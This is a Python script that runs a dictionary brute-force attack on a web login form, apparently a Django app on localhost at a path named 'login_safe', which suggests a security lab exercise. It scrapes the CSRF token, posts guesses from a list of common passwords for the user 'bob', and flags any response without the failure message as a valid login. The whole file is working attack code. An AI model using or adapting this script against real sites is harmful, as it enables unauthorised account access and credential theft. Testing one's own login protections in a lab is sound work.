import requests
from bs4 import BeautifulSoup

URL = "http://localhost:8000/login_safe/"

session = requests.Session()

# Step 1: Get login page to get CSRF token
response = session.get(URL)
soup = BeautifulSoup(response.text, "html.parser")

# Step 2: Extract CSRF token from the form (hidden input)
csrf_token = soup.find("input", {"name": "csrfmiddlewaretoken"})["value"]

usernames = ["bob"]
passwords = ["text", "123456", "pass123", "text43", "password", "force1123", "love123456", "homersimpon", "squidward123", "mrcrabs", "sandy12345", "pineappel1773", "squarepants", "123456", "redqueen", "asteroid"]

for user in usernames:
    for pwd in passwords:
        data = {
            "username": user,
            "password": pwd,
            "csrfmiddlewaretoken": csrf_token,
        }
        headers = {
            "Referer": URL,  # sometimes required
            "X-CSRFToken": csrf_token,
        }
        # Step 3: Send POST request with CSRF token and session cookies
        post_response = session.post(URL, data=data, headers=headers)
        if "Invalid username or password" not in post_response.text:
            print(f"Possible valid login: {user}:{pwd}")
            break
        else:
            print(f"Failed: {user}:{pwd}")
